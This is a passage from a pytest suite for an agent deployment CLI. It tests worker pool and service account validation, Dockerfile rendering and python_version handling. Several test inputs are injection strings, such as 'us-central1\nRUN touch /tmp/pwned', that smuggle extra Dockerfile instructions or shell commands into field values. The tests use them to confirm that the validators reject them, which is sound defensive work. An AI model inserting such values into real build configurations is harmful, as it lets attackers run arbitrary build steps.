  assert captured[0]["env_vars"] == {"GOOGLE_API_KEY": "dotenv-key"}
  dockerfile = (src_dir.parent / "tmp" / "Dockerfile").read_text()
  assert "--express_mode" in dockerfile


# pylint: enable=redefined-outer-name


# _robust_rmtree / _on_rm_error tests


class TestRobustRmtree:
  """Tests for the _robust_rmtree helper."""

  def test_removes_directory_tree(self, tmp_path: Path) -> None:
    """It should remove a normal directory tree."""
    d = tmp_path / "subdir"
    d.mkdir()
    (d / "file.txt").write_text("hello")
    cli_deploy._robust_rmtree(str(d))
    assert not d.exists()

  def test_removes_readonly_files(self, tmp_path: Path) -> None:
    """It should remove a tree containing read-only files."""
    import os
    import stat

    d = tmp_path / "ro_dir"
    d.mkdir()
    ro_file = d / "readonly.txt"
    ro_file.write_text("locked")
    ro_file.chmod(stat.S_IREAD)
    cli_deploy._robust_rmtree(str(d))
    assert not d.exists()

  def test_on_rm_error_clears_readonly_and_retries(
      self, tmp_path: Path
  ) -> None:
    """_on_rm_error should chmod the file and call the removal function."""
    import os
    import stat

    ro_file = tmp_path / "locked.txt"
    ro_file.write_text("data")
    ro_file.chmod(stat.S_IREAD)

    cli_deploy._on_rm_error(os.remove, str(ro_file), None)
    assert not ro_file.exists()


_VALID_WORKER_POOL = (
    "projects/my-gcp-project/locations/us-central1/workerPools/my-private-pool"
)


def test_validate_worker_pool_accepts_full_resource_name() -> None:
  """A well-formed Cloud Build worker pool resource name is accepted."""
  assert cli_deploy._validate_worker_pool(_VALID_WORKER_POOL) == (
      _VALID_WORKER_POOL
  )


@pytest.mark.parametrize(
    "bad_pool",
    [
        "",
        "   ",
        "my-private-pool",
        "projects/p/locations/l/workerPools/",
        "projects/p/locations/l/pools/my-pool",
        "projects/p/workerPools/my-pool",
    ],
)
def test_validate_worker_pool_rejects_malformed_names(bad_pool: str) -> None:
  """Malformed worker pool resource names raise a clear ClickException."""
  with pytest.raises(click.ClickException):
    cli_deploy._validate_worker_pool(bad_pool)


def test_apply_worker_pool_nests_cli_value_into_build_config() -> None:
  """CLI worker_pool is nested under build_config for the Vertex SDK."""
  agent_config: dict[str, Any] = {}
  cli_deploy._apply_worker_pool_to_agent_config(
      agent_config, _VALID_WORKER_POOL
  )
  assert agent_config["build_config"]["worker_pool"] == _VALID_WORKER_POOL
  assert "worker_pool" not in agent_config


def test_apply_worker_pool_pops_top_level_config_key() -> None:
  """Top-level worker_pool in .agent_engine_config.json is nested and removed."""
  agent_config: dict[str, Any] = {"worker_pool": _VALID_WORKER_POOL}
  cli_deploy._apply_worker_pool_to_agent_config(agent_config, None)
  assert agent_config["build_config"]["worker_pool"] == _VALID_WORKER_POOL
  assert "worker_pool" not in agent_config


def test_apply_worker_pool_cli_overrides_config_file() -> None:
  """Explicit CLI worker_pool overrides values from the config file."""
  override = "projects/other/locations/europe-west1/workerPools/compliance-pool"
  agent_config: dict[str, Any] = {
      "build_config": {"worker_pool": _VALID_WORKER_POOL},
  }
  cli_deploy._apply_worker_pool_to_agent_config(agent_config, override)
  assert agent_config["build_config"]["worker_pool"] == override


def test_apply_worker_pool_preserves_other_build_config_fields() -> None:
  """Existing build_config.service_account is kept when adding worker_pool."""
  agent_config: dict[str, Any] = {
      "build_config": {
          "service_account": "builder@example.iam.gserviceaccount.com",
      },
  }
  cli_deploy._apply_worker_pool_to_agent_config(
      agent_config, _VALID_WORKER_POOL
  )
  assert agent_config["build_config"] == {
      "service_account": "builder@example.iam.gserviceaccount.com",
      "worker_pool": _VALID_WORKER_POOL,
  }


def test_to_agent_engine_forwards_worker_pool_in_update_config(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """to_agent_engine puts worker_pool under build_config on runtimes.update."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      worker_pool=_VALID_WORKER_POOL,
  )

  assert len(captured) == 1
  assert captured[0]["build_config"]["worker_pool"] == _VALID_WORKER_POOL


def test_to_agent_engine_reads_worker_pool_from_config_file(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """worker_pool from .agent_engine_config.json is forwarded on deploy."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  (src_dir / ".agent_engine_config.json").write_text(
      json.dumps({"worker_pool": _VALID_WORKER_POOL})
  )

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
  )

  assert captured[0]["build_config"]["worker_pool"] == _VALID_WORKER_POOL
  assert "worker_pool" not in captured[0]


def test_to_agent_engine_rejects_invalid_worker_pool(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """An invalid --worker_pool value fails before calling Agent Engine APIs."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
        worker_pool="not-a-resource-name",
    )

  assert "Invalid worker_pool" in str(exc_info.value)
  assert captured == []


def test_cli_deploy_agent_engine_passes_worker_pool(tmp_path: Path) -> None:
  """--worker_pool reaches to_agent_engine as a keyword argument."""
  agent_dir = tmp_path / "my_agent"
  agent_dir.mkdir()
  runner = CliRunner()
  with mock.patch(
      "src.google.adk.cli.cli_deploy.to_agent_engine"
  ) as mock_to_agent_engine:
    result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "agent_engine",
            f"--worker_pool={_VALID_WORKER_POOL}",
            str(agent_dir),
        ],
        catch_exceptions=False,
    )
    assert result.exit_code == 0
    mock_to_agent_engine.assert_called_once()
    _, kwargs = mock_to_agent_engine.call_args
    assert kwargs["worker_pool"] == _VALID_WORKER_POOL


def _adk_app_template() -> type:
  """Returns the Agent Platform template the class-method catalogue mirrors."""
  frameworks = pytest.importorskip(
      "agentplatform.frameworks",
      reason="Agent Platform deployment is an optional extra.",
  )
  return frameworks.AdkApp


def test_agent_engine_class_methods_match_the_template_operations() -> None:
  """The deployed resource advertises the operations the template registers."""
  adk_app_template = _adk_app_template()
  # register_operations reads nothing off the instance, so call it unbound.
  # Constructing the template would resolve Application Default Credentials,
  # which a unit test must not depend on.
  operations = adk_app_template.register_operations(None)

  declared = {
      (method["name"], method["api_mode"])
      for method in cli_deploy._AGENT_ENGINE_CLASS_METHODS
  }
  registered = {
      (name, api_mode)
      for api_mode, names in operations.items()
      for name in names
  }

  assert declared == registered


def test_agent_engine_class_method_parameters_match_the_template() -> None:
  """Every catalogue schema names what the template's method accepts."""
  adk_app_template = _adk_app_template()

  for method in cli_deploy._AGENT_ENGINE_CLASS_METHODS:
    signature = inspect.signature(getattr(adk_app_template, method["name"]))
    named = {
        name: parameter
        for name, parameter in signature.parameters.items()
        if name != "self"
        and parameter.kind
        not in (parameter.VAR_POSITIONAL, parameter.VAR_KEYWORD)
    }
    absorbs_extras = any(
        parameter.kind is parameter.VAR_KEYWORD
        for parameter in signature.parameters.values()
    )
    declared = method["parameters"]["properties"]

    assert not set(named) - set(declared), method["name"]
    if not absorbs_extras:
      assert not set(declared) - set(named), method["name"]
    assert sorted(method["parameters"]["required"]) == sorted(
        name
        for name, parameter in named.items()
        if parameter.default is parameter.empty
    ), method["name"]


def test_to_agent_engine_sets_gcp_project_and_enterprise_env(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """Tests that to_agent_engine configures GCP project and enterprise env vars."""
  update_config: dict[str, Any] = {}
  fake_agentplatform = types.ModuleType("agentplatform")

  class _FakeRuntimes:

    def create(self, **kwargs: Any) -> Any:
      return types.SimpleNamespace(
          api_resource=types.SimpleNamespace(
              name="projects/p/locations/l/reasoningEngines/e"
          )
      )

    def update(self, *, name: str, config: dict[str, Any]) -> None:
      del name
      nonlocal update_config
      update_config = config

  class _FakeAgentPlatformClient:

    def __init__(self, *args: Any, **kwargs: Any) -> None:
      del args
      del kwargs
      self.runtimes = _FakeRuntimes()

  fake_agentplatform.Client = _FakeAgentPlatformClient
  monkeypatch.setitem(sys.modules, "agentplatform", fake_agentplatform)
  # cli_deploy reaches the SDK through the dependency shim, which binds
  # the module once at its own import. Patching only sys.modules would
  # therefore reach whichever fake happened to be installed first.
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      fake_agentplatform,
  )

  dockerfile_content = None
  orig_rmtree = shutil.rmtree

  def mock_rmtree(path: Any, *args: Any, **kwargs: Any) -> None:
    nonlocal dockerfile_content
    df = Path(path) / "Dockerfile"
    if df.exists():
      dockerfile_content = df.read_text()
    orig_rmtree(path, *args, **kwargs)

  monkeypatch.setattr(shutil, "rmtree", mock_rmtree)

  src_dir = agent_dir(True, False)
  tmp_dir = src_dir.parent / "tmp"

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder=str(tmp_dir),
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
  )

  env_vars = update_config.get("env_vars") or {}
  has_enterprise = (
      "ENV GOOGLE_GENAI_USE_ENTERPRISE=1" in (dockerfile_content or "")
      or env_vars.get("GOOGLE_GENAI_USE_ENTERPRISE") == "1"
  )
  assert (
      has_enterprise
  ), "GOOGLE_GENAI_USE_ENTERPRISE=1 must be set in Dockerfile or env_vars"

  has_project = (
      "ENV GOOGLE_CLOUD_PROJECT=my-gcp-project" in (dockerfile_content or "")
      or env_vars.get("GOOGLE_CLOUD_PROJECT") == "my-gcp-project"
  )
  assert (
      has_project
  ), "GOOGLE_CLOUD_PROJECT=my-gcp-project must be set in Dockerfile or env_vars"

  has_location = (
      "ENV GOOGLE_CLOUD_LOCATION=us-central1" in (dockerfile_content or "")
      or env_vars.get("GOOGLE_CLOUD_LOCATION") == "us-central1"
  )
  assert (
      has_location
  ), "GOOGLE_CLOUD_LOCATION=us-central1 must be set in Dockerfile or env_vars"


@pytest.mark.parametrize(
    "value", ["1", "true", "us-central1", "example.com:my-project", "", None]
)
def test_validate_dockerfile_env_value_accepts_single_line_values(
    value: Any,
) -> None:
  """Ordinary values, including domain-scoped project ids, are accepted."""
  cli_deploy._validate_dockerfile_env_value("GOOGLE_CLOUD_PROJECT", value)


@pytest.mark.parametrize(
    "value",
    [
        "us-central1\nRUN touch /tmp/pwned",
        "us-central1\r\nRUN touch /tmp/pwned",
        "us-central1\n",
        "\nRUN touch /tmp/pwned",
    ],
)
def test_validate_dockerfile_env_value_rejects_multiline_values(
    value: str,
) -> None:
  """A value spanning more than one line is rejected by name, not by value."""
  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy._validate_dockerfile_env_value("GOOGLE_CLOUD_LOCATION", value)
  assert "GOOGLE_CLOUD_LOCATION" in str(exc_info.value)
  assert "RUN touch" not in str(exc_info.value)


@pytest.mark.parametrize(
    "env_name",
    [
        "GOOGLE_GENAI_USE_ENTERPRISE",
        "GOOGLE_CLOUD_PROJECT",
        "GOOGLE_CLOUD_LOCATION",
    ],
)
def test_to_agent_engine_rejects_multiline_env_file_value(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    env_name: str,
) -> None:
  """A multi-line `.env` value must not add instructions to the Dockerfile."""
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)
  # An unset gcloud default project is what lets the .env project win.
  monkeypatch.setattr(
      subprocess, "run", lambda *a, **k: types.SimpleNamespace(stdout="\n")
  )
  created: list[Any] = []
  recording_agentplatform = _make_recording_agentplatform([], created)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )

  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"
  (src_dir / ".env").write_text(f'{env_name}="1\nRUN touch /tmp/pwned"\n')

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project=None if env_name == "GOOGLE_CLOUD_PROJECT" else "my-project",
        region=None if env_name == "GOOGLE_CLOUD_LOCATION" else "us-central1",
        adk_version="1.2.0",
    )

  assert env_name in str(exc_info.value)
  assert "RUN touch" not in str(exc_info.value)
  assert not (tmp_dir / "Dockerfile").exists()
  assert not created, "rejecting the value must not leak an agent engine"


def test_to_gke_without_region_passes_valid_subprocess_args(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """Tests that to_gke passes valid non-None arguments to subprocess commands when region is None."""
  import os

  src_dir = agent_dir(False, False)

  def fake_run(cmd: Any, *args: Any, **kwargs: Any) -> Any:
    for arg in cmd:
      if not isinstance(arg, (str, bytes, os.PathLike)):
        raise TypeError(
            "expected str, bytes or os.PathLike object, not"
            f" {type(arg).__name__}"
        )
    return types.SimpleNamespace(
        stdout="deployment.apps/gke-svc created\nservice/gke-svc created"
    )

  monkeypatch.setattr(subprocess, "run", fake_run)
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)

  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      project="gke-proj",
      region=None,
      cluster_name="my-gke-cluster",
      service_name="gke-svc",
      app_name="agent",
      temp_folder=str(tmp_path),
      port=9090,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      log_level="debug",
      adk_version="1.2.0",
  )


_VALID_SERVICE_ACCOUNT = "my-agent@my-gcp-project.iam.gserviceaccount.com"


def test_validate_service_account_accepts_email() -> None:
  """A well-formed service account email is accepted."""
  assert cli_deploy._validate_service_account(_VALID_SERVICE_ACCOUNT) == (
      _VALID_SERVICE_ACCOUNT
  )


@pytest.mark.parametrize(
    "bad_sa",
    [
        "",
        "   ",
        "not-an-email",
        "missing-domain@",
        "@no-local-part.com",
        "spaces emma.t@example.net",
    ],
)
def test_validate_service_account_rejects_malformed_emails(
    bad_sa: str,
) -> None:
  """Malformed service account emails raise a clear ClickException."""
  with pytest.raises(click.ClickException):
    cli_deploy._validate_service_account(bad_sa)


def test_apply_service_account_sets_top_level_config_field() -> None:
  """CLI service_account is set as a top-level Agent Engine config field."""
  agent_config: dict[str, Any] = {}
  cli_deploy._apply_service_account_to_agent_config(
      agent_config, _VALID_SERVICE_ACCOUNT
  )
  assert agent_config["service_account"] == _VALID_SERVICE_ACCOUNT


def test_apply_service_account_cli_overrides_config_file() -> None:
  """Explicit CLI service_account overrides the config-file value."""
  override = "other@my-gcp-project.iam.gserviceaccount.com"
  agent_config: dict[str, Any] = {
      "service_account": _VALID_SERVICE_ACCOUNT,
  }
  cli_deploy._apply_service_account_to_agent_config(agent_config, override)
  assert agent_config["service_account"] == override


def test_apply_service_account_validates_config_file_value() -> None:
  """service_account from .agent_engine_config.json is validated in place."""
  agent_config: dict[str, Any] = {
      "service_account": _VALID_SERVICE_ACCOUNT,
  }
  cli_deploy._apply_service_account_to_agent_config(agent_config, None)
  assert agent_config["service_account"] == _VALID_SERVICE_ACCOUNT


def test_to_agent_engine_forwards_service_account_in_update_config(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """to_agent_engine puts service_account on runtimes.update config."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      service_account=_VALID_SERVICE_ACCOUNT,
  )

  assert len(captured) == 1
  assert captured[0]["service_account"] == _VALID_SERVICE_ACCOUNT


def test_to_agent_engine_reads_service_account_from_config_file(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """service_account from .agent_engine_config.json is forwarded on deploy."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  (src_dir / ".agent_engine_config.json").write_text(
      json.dumps({"service_account": _VALID_SERVICE_ACCOUNT})
  )

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
  )

  assert captured[0]["service_account"] == _VALID_SERVICE_ACCOUNT


def test_to_agent_engine_reads_service_account_from_env_file(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """GOOGLE_CLOUD_SERVICE_ACCOUNT in .env becomes runtime service_account."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  (src_dir / ".env").write_text(
      f"GOOGLE_CLOUD_SERVICE_ACCOUNT={_VALID_SERVICE_ACCOUNT}\n"
      "OTHER_VAR=keep-me\n"
  )

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
  )

  assert captured[0]["service_account"] == _VALID_SERVICE_ACCOUNT
  # SA email must not leak into the deployed runtime env vars.
  assert "GOOGLE_CLOUD_SERVICE_ACCOUNT" not in captured[0]["env_vars"]
  assert captured[0]["env_vars"]["OTHER_VAR"] == "keep-me"


def test_to_agent_engine_rejects_invalid_service_account(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """An invalid --service_account value fails before Agent Engine APIs."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
        service_account="not-an-email",
    )

  assert "Invalid service_account" in str(exc_info.value)
  assert captured == []


def test_cli_deploy_agent_engine_passes_service_account(
    tmp_path: Path,
) -> None:
  """--service_account reaches to_agent_engine as a keyword argument."""
  agent_dir = tmp_path / "my_agent"
  agent_dir.mkdir()
  runner = CliRunner()
  with mock.patch(
      "src.google.adk.cli.cli_deploy.to_agent_engine"
  ) as mock_to_agent_engine:
    result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "agent_engine",
            f"--service_account={_VALID_SERVICE_ACCOUNT}",
            str(agent_dir),
        ],
        catch_exceptions=False,
    )
    assert result.exit_code == 0
    mock_to_agent_engine.assert_called_once()
    _, kwargs = mock_to_agent_engine.call_args
    assert kwargs["service_account"] == _VALID_SERVICE_ACCOUNT


@pytest.mark.parametrize(
    "python_version,expected_from",
    [
        ("3.11", "FROM python:3.11-slim"),
        ("3.12", "FROM python:3.12-slim"),
        ("3.13", "FROM python:3.13-slim"),
        ("3.12.1", "FROM python:3.12.1-slim"),
    ],
)
def test_render_dockerfile_with_python_version(
    python_version: str, expected_from: str
) -> None:
  """_render_dockerfile renders FROM python:<version>-slim for valid versions."""
  rendered = cli_deploy._render_dockerfile(
      app_name="my_agent",
      port=8080,
      command="api_server",
      install_agent_deps="# No requirements.txt found.",
      service_options=[],
      trace_to_cloud_option="",
      otel_to_cloud_option="",
      allow_origins=None,
      adk_version="1.2.0",
      host_option="--host=0.0.0.0",
      a2a_option="",
      trigger_sources_option="",
      python_version=python_version,
  )
  assert expected_from in rendered


@pytest.mark.parametrize(
    "bad_version",
    [
        "3.12\nRUN echo pwned",
        "3.12\r\nRUN echo pwned",
        "3.10",
        "2.7",
        "",
        "3.12-alpine",
        "3.12; echo pwned",
    ],
)
def test_render_dockerfile_rejects_invalid_python_version(
    bad_version: str,
) -> None:
  """_render_dockerfile raises ClickException on invalid python_version."""
  with pytest.raises(click.ClickException):
    cli_deploy._render_dockerfile(
        app_name="my_agent",
        port=8080,
        command="api_server",
        install_agent_deps="# No requirements.txt found.",
        service_options=[],
        trace_to_cloud_option="",
        otel_to_cloud_option="",
        allow_origins=None,
        adk_version="1.2.0",
        host_option="--host=0.0.0.0",
        a2a_option="",
        trigger_sources_option="",
        python_version=bad_version,
    )


def test_to_agent_engine_renders_python_version_and_pops_config_key(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """to_agent_engine supports python_version from .agent_engine_config.json."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"
  (src_dir / ".agent_engine_config.json").write_text(
      json.dumps({"python_version": "3.12"})
  )

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
  )

  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  assert "FROM python:3.12-slim" in dockerfile_content
  assert "python_version" not in captured[0]


@pytest.mark.parametrize("cli_python_version", ["3.11", "3.13"])
def test_to_agent_engine_cli_python_version_overrides_config_file(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    cli_python_version: str,
) -> None:
  """An explicit python_version wins over .agent_engine_config.json.

  Covers both the value that equals the built-in default (3.11) and a
  different one, so the override cannot depend on a default sentinel.
  """
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"
  (src_dir / ".agent_engine_config.json").write_text(
      json.dumps({"python_version": "3.12"})
  )

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      python_version=cli_python_version,
  )

  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  assert f"FROM python:{cli_python_version}-slim" in dockerfile_content


def test_to_agent_engine_defaults_python_version_without_flag_or_config(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """With neither the flag nor a config key, the image is built on 3.11."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
  )

  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  assert "FROM python:3.11-slim" in dockerfile_content


def test_to_agent_engine_rejects_non_string_python_version_in_config(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """A numeric python_version in .agent_engine_config.json is rejected."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  src_dir = agent_dir(False, False)
  (src_dir / ".agent_engine_config.json").write_text(
      json.dumps({"python_version": 3.12})
  )

  with pytest.raises(click.ClickException, match="must be a string"):
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
    )


def test_to_agent_engine_reports_python_version_override(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """Overriding the config file's python_version prints a notice naming the winner."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  (src_dir / ".agent_engine_config.json").write_text(
      json.dumps({"python_version": "3.12"})
  )

  with mock.patch("click.echo") as mocked_echo:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
        python_version="3.13",
    )

  messages = [str(c[0][0]) for c in mocked_echo.call_args_list if c[0]]
  override_messages = [m for m in messages if "Overriding python_version" in m]
  assert len(override_messages) == 1
  assert "3.13" in override_messages[0]


def test_to_agent_engine_rejects_invalid_python_version_before_copying(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """An invalid python_version fails before any agent source is staged."""
  copytree = _Recorder()
  monkeypatch.setattr(shutil, "copytree", copytree)
  src_dir = agent_dir(False, False)

  with pytest.raises(click.ClickException, match="Invalid python_version"):
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
        python_version="3.10",
    )

  assert not copytree.calls
  assert not (src_dir.parent / "tmp").exists()


def test_to_gke_renders_python_version(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """to_gke renders FROM python:3.12-slim when python_version='3.12'."""
  src_dir = agent_dir(False, False)
  temp_dir = tmp_path / "gke_temp"
  monkeypatch.setattr(
      subprocess,
      "run",
      lambda *a, **k: types.SimpleNamespace(stdout="deployment created"),
  )
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)

  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      temp_folder=str(temp_dir),
      project="my-project",
      region="us-central1",
      cluster_name="my-cluster",
      service_name="my-service",
      app_name="my-app",
      port=8000,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      adk_version="1.2.0",
      log_level="INFO",
      python_version="3.12",
  )

  dockerfile_content = (temp_dir / "Dockerfile").read_text()
  assert "FROM python:3.12-slim" in dockerfile_content


def test_run_renders_python_version(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """run renders FROM python:3.12-slim when python_version='3.12'."""
  src_dir = agent_dir(False, False)
  temp_dir = tmp_path / "run_temp"
  monkeypatch.setattr(subprocess, "run", _Recorder())
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)

  cli_deploy.run(
      agent_folder=str(src_dir),
      provider="cloud_run",
      project="my-project",
      region="us-central1",
      service_name="my-service",
      app_name="my-app",
      temp_folder=str(temp_dir),
      port=8000,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      log_level="INFO",
      verbosity="INFO",
      adk_version="1.2.0",
      python_version="3.12",
  )

  dockerfile_content = (temp_dir / "Dockerfile").read_text()
  assert "FROM python:3.12-slim" in dockerfile_content


@pytest.mark.parametrize(
    "target,deploy_fn",
    [
        ("cloud_run", "run"),
        ("docker", "run"),
        ("agent_engine", "to_agent_engine"),
        ("gke", "to_gke"),
    ],
)
def test_cli_deploy_passes_python_version(
    tmp_path: Path, target: str, deploy_fn: str
) -> None:
  """--python_version on each deploy target reaches its deploy function."""
  agent_dir = tmp_path / "my_agent"
  agent_dir.mkdir()
  runner = CliRunner()

  with mock.patch(f"src.google.adk.cli.cli_deploy.{deploy_fn}") as mock_deploy:
